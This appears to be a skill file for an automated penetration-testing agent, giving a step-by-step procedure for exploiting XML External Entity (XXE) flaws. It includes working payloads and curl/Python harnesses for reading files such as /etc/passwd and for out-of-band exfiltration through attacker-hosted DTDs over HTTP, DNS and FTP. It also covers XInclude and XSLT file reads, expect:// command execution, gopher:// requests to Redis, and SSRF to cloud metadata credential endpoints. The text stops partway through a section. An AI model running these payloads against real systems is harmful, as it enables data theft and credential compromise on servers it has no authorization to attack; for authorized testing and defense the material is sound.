---
name: xxe
category: vulnerabilities
description: Executable XXE procedure with a parser behavior matrix, DOCTYPE, parameter-entity and XInclude probes, blind out-of-band exfiltration, protocol handlers, SSRF escalation, upload-embedded XML, a decision tree, the evidence bar and the platform handoff.
depends_on: [blind-oracle-harness]
---

# XXE

XML External Entity injection is a parser-level failure that enables local file reads, SSRF to internal control planes, denial of service through entity expansion, and in some stacks code execution through XInclude, XSLT or language-specific wrappers. Treat every XML input as untrusted until the parser is proven hardened, including XML embedded inside SVG, Office documents, image metadata and signed assertions.

The procedure: inventory every XML consumer, probe each XML feature independently, establish an oracle (reflection, error, timing or callback), then escalate to files, internal services or code and state the exact boundary crossed.

## Mechanism: the assumption that breaks

| Mechanism | The assumption that breaks | What you can see | First move |
|---|---|---|---|
| DOCTYPE allowed | "DOCTYPE is legacy and harmless" | A declared external entity is resolved and its content substituted | Put a DOCTYPE and entity in a field that is reflected |
| Parse content reflected | "The output escaping protects the parser" | File content appears where the parsed field is rendered | Internal entity in the reflected element |
| No reflection, egress allowed | "If it is not reflected it is not exploitable" | A parameter entity in an external DTD causes an outbound fetch | Host the DTD, chain the file content into the exfil URL |
| Error path | "Validation errors are safe" | Error text quotes the entity content or the resolved path | Entity inside a strict-typed field (integer, enum, date) |
| DOCTYPE blocked | "The DOCTYPE check is the XXE fix" | XInclude or schema-location resolution still fetches | `xi:include` and `xsi:schemaLocation` probes |
| General entities blocked | "Blocking entities blocks XXE" | An external DTD declares its own parameter entities | External DTD probe with nested parameter entities |
| `file://` blocked | "Blocking the scheme closes file read" | `netdoc://`, `jar://` or `php://filter` still reads | Protocol alias probe |
| WAF inspects the XML body | "The WAF parses the body" | UTF-16 or UTF-7 encoded XML bypasses string matching | Re-encode the same document |
| One parse path hardened | "The fix covers the application" | Another consumer (upload, worker, crawler) parses XML with defaults | Inventory every consumer of the same bytes |
| Stored XML | "The write path filter is the defense" | The stored blob is re-parsed by a retrieval or render path | Save the payload, then retrieve the document |
| Typed field | "The field type constrains the value" | The parser error leaks entity content while converting the type | Entity in an integer or enum field |
| XSLT transform | "The transformer only formats output" | `document()` reads local files or fetches URLs | `document()` probe on a transform endpoint |
| Signed XML | "Signature verification protects the assertion" | The parser runs before or independently of the signature check | DTD probe on SAML, JWT-JWS or receipt payloads |
| Binary upload container | "Only XML is XML" | SVG, DOCX, XMP and iXML are parsed server-side | Repackage and upload the container |
| Crawler or importer | "A blind fetcher cannot be attacked" | The crawler parses an attacker-served sitemap with entities | Serve a malicious sitemap through robots.txt |
| Certificate and enrollment endpoints | "PKI services are trusted infrastructure" | Enrollment XML is parsed by default-insecure Java or MSXML parsers | Probe `/ca/`, `/pki/`, `/agent/`, `/certsrv/` |

## Attack Surface

**Consumers to inventory**

- Endpoints accepting `Content-Type: application/xml` or `text/xml`, and JSON-only endpoints that still parse an XML body
- SOAP and WSDL (`?wsdl`, `/ws/`, `/services/`), WCF, BizTalk and WebLogic stacks
- SAML ACS endpoints and IdP metadata import, and every signed or structured auth payload (JWT-JWS, Apple app receipts, Android attestations)
- File uploads accepting SVG, DOCX, XLSX, PPTX, ODT, ODS, XLIFF, PDF, GPX and KML
- Image metadata processors (JPEG and PNG XMP), audio metadata processors (WAV iXML)
- RSS and Atom importers, sitemap processors, web crawlers and SEO tools
- XSLT transform, report, PDF and HTML conversion endpoints
- XML-RPC (`/xmlrpc.php`, `/rpc2`) and legacy document or spell-check utility APIs
- Import-from-URL features: SAML metadata, JWKS, feed URLs, document fetch
- Background workers, async converters, third-party SDKs and CLI tools that parse XML with weaker
  settings than the API
- IDE plugins and build tools that parse project XML (`pom.xml`, `.csproj`, `appengine-web.xml`) on open
- PKI, CA and certificate enrollment services that accept XML

## Discovery Signals

Technology fingerprints that indicate XXE testing opportunities:

| Signal | Where to look | Why it matters |
|---|---|---|
| `Content-Type: application/xml` or `text/xml` | Proxy history, API docs | Direct XML parsing endpoint |
| SOAP or WSDL (`?wsdl`, `/ws/`, `/services/`) | URL paths, sitemap | Java and old .NET SOAP stacks default-insecure |
| SAML SSO (ACS endpoint, `/saml/`, `/sso/`) | Auth flows, IdP metadata import | XML parsed before signature verification |
| File upload accepting SVG, DOCX, XLSX or ODT | Upload forms, avatar and profile endpoints | XML embedded inside binary containers |
| RSS or Atom feed import, sitemap processing | CMS admin, SEO tools, web crawlers | Server fetches and parses external XML |
| XSLT transform endpoints (`/transform`, `/render`) | Report generators, PDF and HTML converters | `document()` and extension functions |
| XML-RPC (`/xmlrpc.php`, `/rpc2`) | WordPress, legacy APIs | `system.multicall` plus entity processing |
| XMP metadata processing | Image upload with server-side resize | JPEG and PNG XMP sections are XML |
| SpellCheck and document-utility APIs | Office integrations, enterprise apps | Legacy XML protocols, rarely hardened |
| Import-from-URL features (SAML metadata, JWKS) | IAM and SSO config panels | Server-side fetch of attacker-controlled XML |
| `Java/*` or `libxml2` in headers and error text | Error messages, callback User-Agent | Parser fingerprint reveals the default configuration |
| IDE and build tool project files | Dev tooling supply chain | Client-side XXE through malicious repositories |

## Parser Behavior Matrix

| Parser or library | Language | External entities by default | Parameter entities | XInclude | XSLT | Known bypass |
|---|---|---|---|---|---|---|
| DocumentBuilderFactory | Java | ON before JDK8u121 | ON | Separate flag | Via TransformerFactory | `netdoc:`, `jar:` protocols |
| SAXParserFactory | Java | ON | ON | Separate flag | N/A | Same as above |
| Xerces-J | Java | ON | ON | ON if configured | N/A | External DTD subset |
| DOM4J SAXReader | Java | ON | ON | Depends on the underlying parser | N/A | `setFeature` often missed |
| libxml2 before 2.9 | C and multi | ON | ON | ON | Via libxslt | Upgrade to 2.9 or later disables by default |
| libxml2 2.9 and later | C and multi | OFF | OFF | Still needs an explicit disable | Via libxslt | XInclude may remain on |
| lxml (Python) | Python | OFF with the defused default | OFF | OFF | ON if XSLT is used | `resolve_entities=True` re-enables |
| SimpleXML and DOMDocument | PHP | ON, libxml2-dependent | ON | ON | Via XSLTProcessor | `LIBXML_NOENT` flag, `expect://` |
| MSXML 6.0 | .NET | OFF | OFF | N/A | Via XslCompiledTransform | `ProhibitDtd=false` re-enables |
| XmlDocument before 4.5.2 | .NET | ON | ON | N/A | N/A | XmlResolver not null |
| NSXMLParser | macOS, iOS | ON | ON | N/A | N/A | `setShouldResolveExternalEntities` |
| Go `encoding/xml` | Go | No entity resolution | N/A | N/A | N/A | Safe by design, but custom parsers may not be |
| xml.etree.ElementTree | Python | No entity resolution | N/A | N/A | N/A | Safe, but `xml.sax` and `xml.dom.pulldom` are not |
| XInclude-capable renderers | Multi | Entity-independent | N/A | Explicitly enabled | Varies | XInclude survives entity fixes |

## Required probe matrix (completion gate)

An XML sink is complete only when every probe below has a verdict with evidence for positive and
negative. Run the whole matrix against every XML-accepting parameter: one miss reveals which parser
feature the target left enabled.

| Probe | What it proves |
|---|---|
| `classic-entity` | DOCTYPE plus an internal entity is resolved and substituted |
| `parameter-entity` | An external DTD with parameter entities is fetched and expanded |
| `xinclude` | XInclude resolution is enabled even when DOCTYPE is blocked |
| `schema-location` | `xsi:schemaLocation` and `xsi:noNamespaceSchemaLocation` are fetched |
| `xslt-document` | A transform resolves `document()` against a file or URL |
| `protocol-alias` | `netdoc:`, `jar:`, `php://filter`, `expect://` or `data://` is reachable |
| `error-path` | A strict-typed field leaks entity content through the error |
| `xpath` | An XML filter or query evaluates attacker XPath (`' or 1=1]`) |
| `xslt-injection` | XSLT elements supplied in the document are executed (`<xsl:value-of>`) |
| `xml-bomb` | Entity expansion reaches a denial-of-service class (`<!ENTITY a "&b;&b;">`) |
| `upload-vector` | A binary container (SVG, OOXML, XMP, iXML) reaches the same parser |
| `second-order` | Stored XML is re-parsed by a retrieval or render path |
| `parser-fingerprint` | Parser family and version from errors, User-Agent or encoding behavior |

Each probe needs two distinct payload families. A single DOCTYPE that returns 200 leaves the
`classic-entity` row open: a DOCTYPE echoed back is not entity expansion.

## Decision tree

```
an XML-accepting sink
|-- parsed content is reflected in the response
|   +-- IN-BAND: internal entity file read; if sanitized, strict-typed field error path
|       (Tests 2 and 4)
|-- nothing reflected, egress allowed
|   +-- OOB: external DTD with parameter entities, exfil over HTTP then DNS (Test 3)
|-- nothing reflected, egress blocked
|   |-- error-based extraction through a typed field (Test 4)
|   |-- file-write path via a language wrapper, then fetch (Tests 4 and 8)
|   +-- second-order: save the XML, find the consumer that renders it (Test 10)
+-- DOCTYPE itself is rejected
    |-- XInclude probe (Test 5)
    |-- schema-location probe (Test 6)
    |-- XSLT document() probe if a transform exists (Test 7)
    +-- upload a container the app parses implicitly (Test 10)
+-- parser fingerprinted but no channel yet
    +-- find the async consumer or a different route into the same parser (Test 11)
```

## Probe harness

Save this once; every block below uses it, so each test differs only in the document. Stdlib only,
so it runs in the image.

```bash
cat > /tmp/obs_xxe.py <<'PY'
import hashlib, os, statistics, time, urllib.error, urllib.parse, urllib.request

BASE = os.environ.get("OBS_BASE", "https://target.example")
HEADERS = {"Content-Type": "application/xml", "User-Agent": os.environ.get("UA", "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/158.0.0.0 Safari/537.36")}

def doc(body, doctype=None, wrap=None):
    """Build a document: doctype first line, body inside the wrap element when given."""
    head = '<?xml version="1.0" encoding="UTF-8"?>\n'
    if wrap:
        inner = body
        body = "<%s>%s</%s>" % (wrap, inner, wrap)
    if doctype:
        return (head + doctype + "\n" + body).encode()
    return (head + body).encode()

def probe(path, body, headers=None, timeout=60.0, method="POST"):
    url = BASE + path
    req = urllib.request.Request(url, data=body, method=method,
                                 headers={**HEADERS, **(headers or {})})
    t0 = time.monotonic()
    try:
        with urllib.request.urlopen(req, timeout=timeout) as r:
            raw, code, hdrs = r.read(), r.status, dict(r.headers)
    except urllib.error.HTTPError as e:
        raw, code, hdrs = e.read(), e.code, dict(e.headers or {})
    except Exception as e:
        return {"status": 0, "len": 0, "sha": "", "ms": int((time.monotonic() - t0) * 1000),
                "raw": b"", "err": repr(e)}
    return {"status": code, "len": len(raw), "sha": hashlib.sha256(raw).hexdigest()[:16],
            "ms": int((time.monotonic() - t0) * 1000), "raw": raw, "hdrs": hdrs}

def fmt(d):
    err = " err=" + d["err"] if d.get("err") else ""
    return "status=%s len=%s sha=%s ms=%s%s" % (d["status"], d["len"], d["sha"], d["ms"], err)

def timed(fn, n=30):
    samples = [fn()["ms"] for _ in range(n)]
    return int(statistics.median(samples)), sorted(samples)[max(0, len(samples) // 4)], samples

def note(path, line):
    with open(path, "a") as fh:
        fh.write(line.rstrip() + "\n")

def write(path, data):
    with open(path, "wb") as fh:
        fh.write(data if isinstance(data, bytes) else data.encode())
    return path
PY
```

Evidence rule for every block: keep the document sent, the full `fmt()` row and the hit or file
content. `record_fact` takes the one-line version of the same thing.

## Test 1: Baseline, consumer inventory and parser fingerprint

Three identical untouched documents first, then inventory every consumer of the same bytes. A
parser you cannot fingerprint is a parser you cannot choose a payload family for.

```bash
T=https://target.example
# platform: reuse captured XML traffic before sending anything again
# traffic_search(host="target.example", body_contains="<soap:Envelope")
# traffic_search(host="target.example", body_contains="<!DOCTYPE")
# traffic_get(id="<row id>"); traffic_blob(hash="<sha256>") when the pair was truncated
cat > /tmp/req.xml <<'XML'
<?xml version="1.0" encoding="UTF-8"?>
<import><name>baseline</name></import>
XML
for i in 1 2 3; do
  curl -sS -D "/tmp/x.$i.h" -o "/tmp/x.$i" \
    -w 'status=%{http_code} len=%{size_download} ttfb=%{time_starttransfer}\n' \
    -H 'Content-Type: application/xml' -H "User-Agent: $UA" \
    --data-binary @/tmp/req.xml "$T/api/import"
done
sha256sum /tmp/x.1 /tmp/x.2 /tmp/x.3
grep -iE '^(server|x-powered-by|content-type|etag):' /tmp/x.1.h
```

```bash
# the same body under every XML-flavoured content type: JSON-only endpoints often parse it
for ct in application/xml text/xml application/soap+xml image/svg+xml application/json; do
  code=$(curl -sS -o /tmp/ct.out -w '%{http_code}' -H "Content-Type: $ct" \
    --data-binary @/tmp/req.xml "$T/api/import")
  echo "$ct status=$code len=$(wc -c < /tmp/ct.out)"
done
# parser fingerprint from the error path: malformed document against a valid one
printf '<r><unclosed></r>' > /tmp/bad.xml
curl -sS -o /tmp/bad.out -w 'bad status=%{http_code}\n' \
  --data-binary @/tmp/bad.xml -H 'Content-Type: application/xml' "$T/api/import"
grep -oiE 'libxml2|xerces|msxml|expat|javax\.xml|System\.Xml|SAXParseException|XMLParseError' \
  /tmp/bad.out | sort -u
```

Rules for this test:

- Establish the oracle before the payload: an error shape, a length or ETag difference, or a
  callback. Normalize responses (length, digest, ETag) before comparing them.
- Wait five minutes or more before calling a channel dead: async processors and job queues have
  multi-minute latency, and a 30 to 40 second delay has been observed on a live pipeline.
- Fingerprint the parser from the error text and from the User-Agent that arrives at the callback
  (`Java/1.8.0_144` means a default-insecure Java stack, `libxml2` and `Xerces` name the library).
- Every `application/xml` or `text/xml` route is one consumer; the upload handler, preview
  converter, crawler and background worker are separate consumers with separate settings.
- A JSON-only endpoint that returns 415 for XML is a fact; retest it later with the full probe
  matrix because routing and content negotiation change between deployments.

## Test 2: Classic in-band entity and file read

```bash
cat > /tmp/xxe.xml <<'XML'
<?xml version="1.0" encoding="UTF-8"?>
<!DOCTYPE r [<!ENTITY xxe SYSTEM "file:///etc/passwd">]>
<r><name>&xxe;</name></r>
XML
curl -sS -o /tmp/xxe.out -w 'linux status=%{http_code} len=%{size_download}\n' \
  --data-binary @/tmp/xxe.xml -H 'Content-Type: application/xml' "$T/api/import"
grep -E '^root:|daemon:' /tmp/xxe.out | head -2

cat > /tmp/xxe.win.xml <<'XML'
<?xml version="1.0" encoding="UTF-8"?>
<!DOCTYPE r [<!ENTITY xxe SYSTEM "file:///c:/windows/win.ini">]>
<r><name>&xxe;</name></r>
XML
curl -sS -o /tmp/xxe.win.out -w 'win status=%{http_code} len=%{size_download}\n' \
  --data-binary @/tmp/xxe.win.xml -H 'Content-Type: application/xml' "$T/api/import"
grep -E '^\[fonts\]|^\[extensions\]' /tmp/xxe.win.out | head -2
```

```bash
# the XML is a field value in form-wrapped endpoints, so URL-encode the whole document
curl -sS -o /tmp/xxe.form.out -w 'form status=%{http_code} len=%{size_download}\n' \
  --data-urlencode 'xml@/tmp/xxe.xml' "$T/api/import"
# UTF-16 with a BOM: byte-level filters see nothing recognisable, the parser still decodes it
python3 - <<'PY'
xml = open('/tmp/xxe.xml').read()
open('/tmp/xxe.utf16.xml', 'wb').write(b'\xff\xfe' + xml.encode('utf-16-le'))
PY
curl -sS -o /tmp/xxe.utf16.out -w 'utf16 status=%{http_code} len=%{size_download}\n' \
  --data-binary @/tmp/xxe.utf16.xml -H 'Content-Type: application/xml' "$T/api/import"
```

Rules for this test:

- A 200 with the DOCTYPE echoed back is not entity expansion; the file content in the response is.
- `/etc/passwd` instead of `/etc/shadow` is a permissions statement about the web server user, not a
  parser limitation.
- An endpoint that does not reflect anything is not "no XXE": switch to the external DTD pattern in
  Test 3.
- A DOCTYPE accepted but no entity expansion means the parser allows declarations without
  resolution; continue down the decision tree instead of concluding the class is closed.

## Test 3: Out-of-band parameter entities and external DTD

When nothing is reflected, the external DTD carries the payload: the target fetches it, expands the
parameter entities inside it, and the file content travels in the URL of the second fetch. This is
the quietest confirmation because it needs no reflection and no valid file path in the request.

```bash
# platform: mint the collaborator first, then read configured before trusting the URL
# oob_create(purpose="XXE OOB on /api/import", ttl_minutes=60)
OAST='http://<token>.<host_hint>'
cat > /tmp/evil.dtd <<'DTD'
<!ENTITY % f SYSTEM "file:///etc/hostname">
<!ENTITY % e "<!ENTITY &#x25; exfil SYSTEM 'http://<token>.<host_hint>/?d=%f;'>">
%e;
%exfil;
DTD
# the target must be able to fetch the DTD: host it on an operator-exposed host, or push it to
# the collaborator host when that host serves static files
python3 -m http.server 8080 --directory /tmp
cat > /tmp/xxe.oob.xml <<'XML'
<?xml version="1.0" encoding="UTF-8"?>
<!DOCTYPE r [<!ENTITY % dtd SYSTEM "http://<token>.<host_hint>/evil.dtd"> %dtd;]>
<r><name>probe</name></r>
XML
curl -sS -o /tmp/xxe.oob.out -w 'oob status=%{http_code} len=%{size_download} total=%{time_total}\n' \
  --data-binary @/tmp/xxe.oob.xml -H 'Content-Type: application/xml' "$T/api/import"
# platform: oob_hits(token="<token>", after_id=0, wait_seconds=120) until both fetches arrive:
# the DTD request and the exfil request whose query string carries the file content.
```

```bash
# DNS-only variant: the file content becomes a subdomain label, which survives HTTP egress blocks
cat > /tmp/evil.dns.dtd <<'DTD'
<!ENTITY % f SYSTEM "file:///etc/hostname">
<!ENTITY % e "<!ENTITY &#x25; exfil SYSTEM 'http://%f;.<token>.<host_hint>/'>">
%e;
%exfil;
DTD
cat > /tmp/xxe.dns.xml <<'XML'
<?xml version="1.0" encoding="UTF-8"?>
<!DOCTYPE r [<!ENTITY % dtd SYSTEM "http://<token>.<host_hint>/evil.dns.dtd"> %dtd;]>
<r><name>probe</name></r>
XML
curl -sS -o /tmp/xxe.dns.out -w 'dns status=%{http_code} len=%{size_download}\n' \
  --data-binary @/tmp/xxe.dns.xml -H 'Content-Type: application/xml' "$T/api/import"
```

Rules for this test:

- Keep the target file path inside your DTD, not in the XML you send, so the path never appears in
  the target's outbound request logs or in its WAF strings.
- Nested parameter entities are the standard blind pattern: `%f` declares the file, `%e` builds the
  entity that contains the exfil URL, and `%exfil;` fires it.
- One unique token per probe: a hit must attribute to one document, one DTD and one parameter.
- Parameter entities in an external DTD work when general entities are blocked at the application
  layer; the two are separate switches.

## Test 4: Blind and constrained channels

| Technique | How it works | When to use | Example |
|---|---|---|---|
| External DTD callback | A parameter entity loads the attacker DTD, which chains file content into an HTTP exfil URL | Entity content is not reflected | `<!ENTITY % dtd SYSTEM "http://atk/evil.dtd"> %dtd;` |
| Error-based extraction | An entity inside a strict-typed field makes the parser error quote the content | Error messages are visible | Entity in an `operatorId` field so the integer conversion fails with the file content |
| FTP data exfil | Passive-mode FTP leaks multi-line file content line by line | HTTP exfil truncates at newlines | `<!ENTITY % f SYSTEM "ftp://atk:21/%f;">` |
| PHP filter chain | `php://filter/convert.base64-encode/resource=FILE` in the entity | PHP backend and binary or special-character content | `php://filter/convert.base64-encode/resource=/etc/passwd` |
| DNS exfil | File content becomes a subdomain label | Firewall blocks HTTP egress but allows DNS | `http://%f;.atk.tld/` for hostnames and single-line secrets |
| Nested parameter entities | `%e` defines `%exfil` which fetches a URL containing the file content | The most common blind XXE pattern | Standard OOB DTD above |
| `jar:` protocol | `jar:http://atk/file.jar!/entry` forces a fetch and a temp file write | Java-only parser confirmation | Confirms the stack and may write a file |
| XInclude fallback | `<xi:include><xi:fallback>` leaks parse errors | DTD blocked but XInclude enabled | XInclude with a fallback branch |

```bash
# error-based extraction: loop over strict-typed fields and read the error text
python3 - <<'PY'
exec(open('/tmp/obs_xxe.py').read())
fields = ["operatorId", "id", "amount", "count", "status"]
for f in fields:
    body = doc("<%s>&xxe;</%s>" % (f, f),
               doctype='<!DOCTYPE operation [<!ENTITY xxe SYSTEM "file:///etc/passwd">]>',
               wrap="operation")
    d = probe("/api/operation", body)
    print(f, fmt(d), d["raw"][:160])
PY
```

```bash
# PHP filter chain in the entity: base64 survives binary content and special characters
cat > /tmp/xxe.php.xml <<'XML'
<?xml version="1.0" encoding="UTF-8"?>
<!DOCTYPE r [<!ENTITY xxe SYSTEM "php://filter/convert.base64-encode/resource=/etc/passwd">]>
<r><name>&xxe;</name></r>
XML
curl -sS -o /tmp/xxe.php.out -w 'phpfilter status=%{http_code} len=%{size_download}\n' \
  --data-binary @/tmp/xxe.php.xml -H 'Content-Type: application/xml' "$T/api/import"

# FTP passive: multi-line files leak line by line where HTTP truncates at a newline.
# Keep the parameter entity in the external DTD: PE references inside internal-subset entity
# values are a well-formedness violation that strict parsers reject.
cat > /tmp/evil.ftp.dtd <<'DTD'
<!ENTITY % f SYSTEM "file:///etc/passwd">
<!ENTITY % e "<!ENTITY &#x25; exfil SYSTEM 'ftp://<token>.<host_hint>:21/%f;'>">
%e;
%exfil;
DTD
cat > /tmp/xxe.ftp.xml <<'XML'
<?xml version="1.0" encoding="UTF-8"?>
<!DOCTYPE r [<!ENTITY % dtd SYSTEM "http://<token>.<host_hint>/evil.ftp.dtd"> %dtd;]>
<r><name>probe</name></r>
XML
curl -sS -o /tmp/xxe.ftp.out -w 'ftp status=%{http_code}\n' \
  --data-binary @/tmp/xxe.ftp.xml -H 'Content-Type: application/xml' "$T/api/import"

# jar: forces an HTTP fetch plus a temp file write, and proves the parser is Java
cat > /tmp/xxe.jar.xml <<'XML'
<?xml version="1.0" encoding="UTF-8"?>
<!DOCTYPE r [<!ENTITY xxe SYSTEM "jar:http://<token>.<host_hint>/evil.jar!/probe">]>
<r><name>&xxe;</name></r>
XML
curl -sS -o /tmp/xxe.jar.out -w 'jar status=%{http_code}\n' \
  --data-binary @/tmp/xxe.jar.xml -H 'Content-Type: application/xml' "$T/api/import"
```

Rules for this test:

- When standard channels are blocked, move down the chain: error-based extraction first, FTP passive
  for multi-line files, DNS for single-line secrets. Each channel bypasses a different egress filter.
- Error-based extraction needs a field whose conversion fails loudly; try identifier, numeric, date
  and enum fields in one batch, the way the Twitter SXMP report leaked file content through an
  integer field.
- FTP exfil requires the target to reach port 21 and the client to accept passive mode; a timeout is
  not proof the entity was not resolved.
- A blind callback is contact, not impact: keep hunting for the consumer that renders the stored or
  fetched content, because that is where the file becomes visible.

## Test 5: XInclude when DOCTYPE is blocked

XInclude is a separate parser feature: a DOCTYPE filter does nothing about it, and it is often left
on after entity resolution is disabled.

```bash
cat > /tmp/xinclude.xml <<'XML'
<?xml version="1.0" encoding="UTF-8"?>
<root xmlns:xi="http://www.w3.org/2001/XInclude">
  <xi:include parse="text" href="file:///etc/passwd"/>
</root>
XML
curl -sS -o /tmp/xi.out -w 'xinclude status=%{http_code} len=%{size_download}\n' \
  --data-binary @/tmp/xinclude.xml -H 'Content-Type: application/xml' "$T/api/import"
grep -E '^root:|^daemon:' /tmp/xi.out | head -2

# the fallback element is a channel of its own: it can leak the error text when the include fails
cat > /tmp/xinclude.fallback.xml <<'XML'
<?xml version="1.0" encoding="UTF-8"?>
<root xmlns:xi="http://www.w3.org/2001/XInclude">
  <xi:include href="file:///etc/passwd" parse="text">
    <xi:fallback>include-failed</xi:fallback>
  </xi:include>
</root>
XML
curl -sS -o /tmp/xi.fb.out -w 'fallback status=%{http_code} len=%{size_download}\n' \
  --data-binary @/tmp/xinclude.fallback.xml -H 'Content-Type: application/xml' "$T/api/import"
grep -oiE 'include-failed|javax\.xml|SAXParseException|resource' /tmp/xi.fb.out | sort -u
```

Rules for this test:

- XInclude is processed by the application parser, so a raw XML route and a document converter can
  differ; test the converter when the API rejects DOCTYPE.
- The fallback branch distinguishes "XInclude ran and failed" from "XInclude was never processed".
- XInclude in a rendering or preview pipeline is the high-value case: the included file content may
  land in the generated PDF or HTML.

## Test 6: Schema-location SSRF

Schema resolution fires even where DOCTYPE is rejected, because it is a different fetch path.

```bash
cat > /tmp/schema.xml <<'XML'
<?xml version="1.0" encoding="UTF-8"?>
<root xmlns:xsi="http://www.w3.org/2001/XMLSchema-instance"
      xsi:schemaLocation="http://schemas.example/ http://<token>.<host_hint>/probe.xsd">
  <name>probe</name>
</root>
XML
curl -sS -o /tmp/schema.out -w 'schema status=%{http_code} len=%{size_download}\n' \
  --data-binary @/tmp/schema.xml -H 'Content-Type: application/xml' "$T/api/import"

cat > /tmp/schema.nons.xml <<'XML'
<?xml version="1.0" encoding="UTF-8"?>
<root xmlns:xsi="http://www.w3.org/2001/XMLSchema-instance"
      xsi:noNamespaceSchemaLocation="http://<token>.<host_hint>/probe2.xsd">
  <name>probe</name>
</root>
XML
curl -sS -o /tmp/schema.nons.out -w 'noNamespace status=%{http_code} len=%{size_download}\n' \
  --data-binary @/tmp/schema.nons.xml -H 'Content-Type: application/xml' "$T/api/import"
```

Rules for this test:

- A schema fetch is SSRF, not file read: point the second URL at internal services and read the
  response only when the parsed document reflects it.
- When `xsi:schemaLocation` is filtered, try `xsi:noNamespaceSchemaLocation`; they are different
  attributes with the same outbound effect.
- Test both attributes separately on every XML sink; filters commonly cover one and not the other.
- The fetch proves the parser and the egress path; the impact needs the internal response or a
  credential arriving at your listener.

## Test 7: XSLT document()

A transform endpoint is a parser with file and network access by design. `document()` reads a file
or fetches a URL, and `xsl:copy-of` places the result in the output.

```bash
cat > /tmp/xslt.xsl <<'XML'
<?xml version="1.0" encoding="UTF-8"?>
<xsl:stylesheet version="1.0" xmlns:xsl="http://www.w3.org/1999/XSL/Transform">
  <xsl:template match="/">
    <xsl:copy-of select="document('file:///etc/passwd')"/>
  </xsl:template>
</xsl:stylesheet>
XML
curl -sS -o /tmp/xslt.out -w 'xslt status=%{http_code} len=%{size_download}\n' \
  --data-binary @/tmp/xslt.xsl -H 'Content-Type: application/xml' "$T/api/transform"
grep -E '^root:|^daemon:' /tmp/xslt.out | head -2

# network variant: document() against the collaborator proves outbound from the XSLT engine
cat > /tmp/xslt.oob.xsl <<'XML'
<?xml version="1.0" encoding="UTF-8"?>
<xsl:stylesheet version="1.0" xmlns:xsl="http://www.w3.org/1999/XSL/Transform">
  <xsl:template match="/">
    <xsl:copy-of select="document('http://<token>.<host_hint>/xslt')"/>
  </xsl:template>
</xsl:stylesheet>
XML
curl -sS -o /tmp/xslt.oob.out -w 'xslt-oob status=%{http_code}\n' \
  --data-binary @/tmp/xslt.oob.xsl -H 'Content-Type: application/xml' "$T/api/transform"
```

Rules for this test:

- Some engines require the stylesheet in the input document, through `<?xml-stylesheet?>` or a
  transform field; try both a direct stylesheet upload and an embedded processing instruction.
- Extension functions can reach the filesystem or the network even when `document()` is blocked;
  fingerprint the XSLT processor before concluding.
- XSLT that renders a report or PDF is a file-disclosure and SSRF surface with a readable output.

## Test 8: Protocol handlers

| Protocol | OS or runtime | Capability | Example |
|---|---|---|---|
| `file://` | All | Local file read | `file:///etc/passwd`, `file:///c:/windows/win.ini` |
| `http://` | All | SSRF and OOB exfil | `http://169.254.169.254/latest/meta-data/` |
| `https://` | All | SSRF with TLS | `https://internal-api/admin` |
| `ftp://` | All when an FTP client exists | Multi-line exfil and port scan | `ftp://atk:21/` with passive mode |
| `gopher://` | Linux, libcurl, older PHP | Raw TCP to Redis, SMTP, FastCGI | `gopher://127.0.0.1:6379/_SET%20key%20val` |
| `jar://` | Java | HTTP fetch plus temp file write | `jar:http://atk/evil.jar!/file` |
| `netdoc://` | Java, Xerces | File read that bypasses a `file://` block | `netdoc:///etc/passwd` |
| `php://filter` | PHP | Base64 file read and stream wrappers | `php://filter/convert.base64-encode/resource=/etc/passwd` |
| `expect://` | PHP with the expect module | Command execution | `expect://id` |
| `data://` | PHP and some others | Inline payload delivery | `data://text/plain;base64,BASE64PAYLOAD` |
| Cloud metadata | AWS, GCP, Azure | Credential theft | `http://169.254.169.254/`, `http://metadata.google.internal/`, `http://169.254.169.254/metadata/identity/oauth2/token` |

```bash
# in-image: probe every scheme with one loop, then keep the responses that differ
python3 - <<'PY'
exec(open('/tmp/obs_xxe.py').read())
entities = {
    "file": "file:///etc/passwd",
    "netdoc": "netdoc:///etc/passwd",
    "phpfilter": "php://filter/convert.base64-encode/resource=/etc/passwd",
    "expect": "expect://id",
    "data": "data://text/plain;base64,b2JzaWRyYQ==",
    "http": "http://<token>.<host_hint>/proto",
    "jar": "jar:http://<token>.<host_hint>/j.jar!/x",
    "gopher": "gopher://127.0.0.1:6379/_SET%20k%20v",
}
for name, ent in entities.items():
    body = doc("<name>&x;</name>", doctype='<!DOCTYPE r [<!ENTITY x SYSTEM "%s">]>' % ent)
    d = probe("/api/import", body)
    print(name, fmt(d), d["raw"][:100])
PY
```

```bash
# cloud metadata through the entity: the credential path is the impact, and it may be reflected
cat > /tmp/metadata.xml <<'XML'
<?xml version="1.0" encoding="UTF-8"?>
<!DOCTYPE r [<!ENTITY x SYSTEM "http://169.254.169.254/latest/meta-data/iam/security-credentials/">]>
<r><name>&x;</name></r>
XML
curl -sS -o /tmp/metadata.out -w 'aws status=%{http_code} len=%{size_download}\n' \
  --data-binary @/tmp/metadata.xml -H 'Content-Type: application/xml' "$T/api/import"
grep -oE '[A-Za-z0-9_-]+/' /tmp/metadata.out | head -3
# GCP and Azure use different hosts and headers; an OOB hit from the entity URL is the first proof
```

Rules for this test:

- When `file://` is blocked, try `netdoc://` on Java and `php://filter` on PHP before giving up.
- `gopher://` is raw TCP: it can reach Redis, SMTP and FastCGI, and it is often forgotten by scheme
  filters.
- `jar:` proves the parser is Java and may write a temp file; `netdoc:` is a file read that bypasses
  naive string filters.
- A cloud metadata response in the parsed output is credential material: treat it as the impact and
  validate the credential with the `validating-credentials` skill instead of stopping at the read.

## Test 9: XXE to SSRF escalation

When you confirm XXE, escalate to internal service access before chasing files. The internal
response body in your artifact is the difference between an SSRF indicator and an impact.

```bash
# in-image: one loop over the metadata and co-located service endpoints
python3 - <<'PY'
exec(open('/tmp/obs_xxe.py').read())
targets = [
    ("aws", "http://169.254.169.254/latest/meta-data/iam/security-credentials/"),
    ("gcp", "http://metadata.google.internal/computeMetadata/v1/"),
    ("azure", "http://169.254.169.254/metadata/identity/oauth2/token"),
    ("docker", "http://127.0.0.1:2375/version"),
    ("kubelet", "http://127.0.0.1:10255/pods"),
    ("solr", "http://127.0.0.1:8983/solr/admin/cores"),
    ("axis", "http://127.0.0.1:8080/axis2/services/Version"),
]
for name, url in targets:
    body = doc("<name>&x;</name>", doctype='<!DOCTYPE r [<!ENTITY x SYSTEM "%s">]>' % url)
    d = probe("/api/import", body)
    print(name, fmt(d), d["raw"][:120])
PY
```

```bash
# timing port map: 30 samples per port, compare the bottom quartile, not the mean
